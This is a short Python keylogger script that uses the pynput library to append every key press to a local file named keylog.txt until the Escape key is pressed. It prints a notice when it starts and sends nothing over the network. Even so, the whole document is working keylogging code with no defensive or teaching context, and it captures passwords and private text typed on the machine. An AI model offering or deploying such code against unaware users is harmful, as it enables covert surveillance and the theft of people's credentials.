from pynput.keyboard import Listener,Key


def on_press(key):
    file = open("keylog.txt", "a")
    file.write(f"{key}\n")
def on_release(key):
    if key == Key.esc:   
        return False  
    
print("Key logger started... Press ESC to stop.")
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()